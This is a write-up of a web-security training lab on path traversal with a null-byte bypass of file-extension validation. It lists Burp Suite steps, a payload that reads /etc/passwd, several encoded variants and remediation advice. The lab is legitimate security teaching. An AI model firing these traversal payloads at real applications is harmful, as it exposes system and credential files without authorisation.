# Lab: File path traversal, validation of file extension with null byte bypass

**Difficulty:** Practitioner  
**Status:** Solved  
**Category:** Path Traversal

### Objective
Bypass file extension validation using a null byte and retrieve the contents of `/etc/passwd`.

### Vulnerability
The application validates that the supplied filename ends with an expected file extension, such as `.png`.

However, the application uses a null byte (`%00`) to terminate the filename during file processing in the vulnerable environment. This allows the extension validation and actual file access to behave differently.

### Exploitation

1. Open the lab and browse the product page.
2. Intercept a product image request using Burp Suite.
3. Send the request to Repeater.
4. Locate the `filename` parameter.
5. Replace its value with:

**Payload:**
```text
../../../etc/passwd%00.png
```

6. Send the request.
7. Observe the response containing the contents of `/etc/passwd`.

### Alternative Payloads

**1. Different traversal depths**
```text
../../../../etc/passwd%00.png
../../../../../etc/passwd%00.png
```

**2. URL-encoded null byte**
```text
../../../etc/passwd%00.png
```

**3. Encoded traversal with null byte**
```text
..%2f..%2f..%2fetc%2fpasswd%00.png
```

**4. Double URL-encoded variation**
```text
..%252f..%252f..%252fetc%252fpasswd%2500.png
```

*Note: These are alternative testing variations, not confirmed working payloads for this lab. Null byte handling depends on the application, language, and underlying file APIs.*

### Key Finding
The application relied on file extension validation without safely handling null bytes. This allowed the extension check to be bypassed and an unintended system file to be accessed.

### Remediation
- Never rely solely on filename extensions for file access control.
- Reject null bytes and other invalid filename characters.
- Canonicalize and validate file paths before accessing files.
- Use an allowlist of permitted filenames.
- Use secure file-handling APIs and keep file access restricted to an authorized directory.

### References
- [PortSwigger - Path Traversal](https://portswigger.net/web-security/file-path-traversal)
- [PortSwigger - Lab: Null Byte Bypass](https://portswigger.net/web-security/file-path-traversal/lab-validate-file-extension-null-byte-bypass)
